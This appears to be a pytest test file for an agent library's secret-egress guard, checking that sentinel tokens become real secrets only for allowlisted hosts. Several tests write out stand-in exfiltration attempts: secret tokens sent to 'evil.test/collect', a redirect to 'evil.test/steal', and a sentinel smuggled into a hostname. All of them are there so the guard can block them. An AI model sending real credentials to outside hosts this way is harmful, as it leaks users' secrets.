"""Secret-egress firewall: sentinels become real secrets only for allowlisted hosts (#7122)."""

import logging
import socket
from unittest.mock import patch

import pytest

httpx = pytest.importorskip("httpx")

import praisonaiagents.secrets as secrets  # noqa: E402
from praisonaiagents.policy import PolicyEngine, create_network_policy  # noqa: E402
from praisonaiagents.secrets import (  # noqa: E402
    EgressGuardProtocol,
    HostAllowlistEgressGuard,
    SecretRef,
    get_egress_guard,
    sentinelize,
    set_egress_guard,
)
from praisonaiagents.tools import url_safety  # noqa: E402

SECRET = "egress-test-secret-7122"


@pytest.fixture(autouse=True)
def _isolate(monkeypatch):
    monkeypatch.setattr(secrets, "_sentinel_to_secret", {})
    monkeypatch.setattr(secrets, "_secret_to_sentinel", {})
    monkeypatch.setattr(secrets, "_sentinel_refs", {})
    monkeypatch.setattr(secrets, "_redaction_values", set())
    monkeypatch.setattr(secrets, "_egress_guard", None)
    monkeypatch.delenv("ALLOW_LOCAL_CRAWL", raising=False)


@pytest.fixture
def wire(monkeypatch):
    """Capture requests that reach the transport; resolve every host publicly."""
    sent = []
    redirect = {}

    def handler(request):
        # Snapshot: safe_stream restores sentinels on the request after send.
        sent.append(httpx.Request(request.method, request.url, headers=httpx.Headers(request.headers)))
        loc = redirect.get(request.headers["host"])
        if loc:
            return httpx.Response(302, headers={"location": loc})
        return httpx.Response(200, text="ok")

    real_client = httpx.Client
    monkeypatch.setattr(httpx, "Client", lambda **kw: real_client(transport=httpx.MockTransport(handler), **kw))
    addr = [(socket.AF_INET, socket.SOCK_STREAM, 0, "", ("93.184.216.34", 0))]
    with patch.object(url_safety.socket, "getaddrinfo", return_value=addr):
        yield sent, redirect


def test_no_guard_refuses_sentinel_request(wire, caplog):
    sent, _ = wire
    token = sentinelize(SECRET)
    with caplog.at_level(logging.WARNING, logger=url_safety.__name__):
        with pytest.raises(url_safety.UnsafeURLError):
            url_safety.safe_fetch("https://api.example.com/v1", headers={"X-Api-Key": token})
    assert sent == []
    assert "api.example.com" in caplog.text


def test_allowed_host_receives_real_secret_and_request_keeps_sentinel(wire):
    sent, _ = wire
    set_egress_guard(HostAllowlistEgressGuard(["api.example.com"]))
    token = sentinelize(SECRET)
    resp = url_safety.safe_fetch("https://api.example.com/v1", headers={"Authorization": f"Bearer {token}"})
    assert sent[0].headers["authorization"] == f"Bearer {SECRET}"
    assert SECRET not in str(resp.request.headers)
    assert token in resp.request.headers["authorization"]


def test_disallowed_host_is_refused(wire):
    sent, _ = wire
    set_egress_guard(HostAllowlistEgressGuard(["api.example.com"]))
    token = sentinelize(SECRET)
    with pytest.raises(url_safety.UnsafeURLError, match="evil.test"):
        url_safety.safe_fetch("https://evil.test/collect", headers={"X-Api-Key": token})
    with pytest.raises(url_safety.UnsafeURLError):
        url_safety.safe_fetch(f"https://evil.test/collect?k={token}")
    assert sent == []


def test_query_sentinel_released_for_allowed_host(wire):
    sent, _ = wire
    set_egress_guard(HostAllowlistEgressGuard(["*.example.com"]))
    token = sentinelize(SECRET)
    url_safety.safe_fetch(f"https://api.example.com/v1?key={token}")
    assert f"key={SECRET}" in str(sent[0].url)


def test_redirect_to_other_host_is_regated(wire):
    sent, redirect = wire
    set_egress_guard(HostAllowlistEgressGuard(["api.example.com"]))
    redirect["api.example.com"] = "https://evil.test/steal"
    token = sentinelize(SECRET)
    with pytest.raises(url_safety.UnsafeURLError, match="evil.test"):
        url_safety.safe_fetch("https://api.example.com/v1", headers={"X-Api-Key": token})
    assert len(sent) == 1


def test_request_without_sentinel_is_unchanged(wire):
    sent, _ = wire
    url_safety.safe_fetch("https://anywhere.test/", headers={"X-Api-Key": "plain"})
    assert sent[0].headers["x-api-key"] == "plain"


def test_host_allowlist_guard_decisions():
    guard = HostAllowlistEgressGuard(["api.example.com", "*.corp.test"])
    assert isinstance(guard, EgressGuardProtocol)
    assert guard.allow_egress("API.example.com.", None)
    assert guard.allow_egress("x.corp.test", None)
    assert not guard.allow_egress("example.com", None)
    assert not guard.allow_egress(f"{sentinelize(SECRET)}.corp.test", None)
    assert not HostAllowlistEgressGuard().allow_egress("api.example.com", None)


def test_host_allowlist_guard_honours_policy_engine():
    engine = PolicyEngine()
    engine.add_policy(create_network_policy(deny_hosts=["api.example.com"]))
    guard = HostAllowlistEgressGuard(["*.example.com"], policy=engine)
    assert not guard.allow_egress("api.example.com", None)
    assert guard.allow_egress("ok.example.com", None)


def test_sentinel_for_resolves_ref_without_exposing_value(monkeypatch):
    monkeypatch.setenv("EGRESS_TEST_KEY_7122", SECRET)
    ref = SecretRef(source="env", id="EGRESS_TEST_KEY_7122")
    seen = []

    class _Recorder(HostAllowlistEgressGuard):
        def allow_egress(self, host, r):
            seen.append(r)
            return super().allow_egress(host, r)

    guard = _Recorder(["api.example.com"])
    token = guard.sentinel_for(ref)
    assert SECRET not in token and token.startswith("oc-sent-")
    set_egress_guard(guard)
    assert get_egress_guard() is guard
    assert url_safety._release_secrets(f"k={token}", "api.example.com") == f"k={SECRET}"
    assert seen == [ref]


def test_sentinel_for_missing_secret_raises(monkeypatch):
    monkeypatch.delenv("EGRESS_TEST_MISSING_7122", raising=False)
    with pytest.raises(ValueError):
        HostAllowlistEgressGuard(["a.test"]).sentinel_for(SecretRef(source="env", id="EGRESS_TEST_MISSING_7122"))
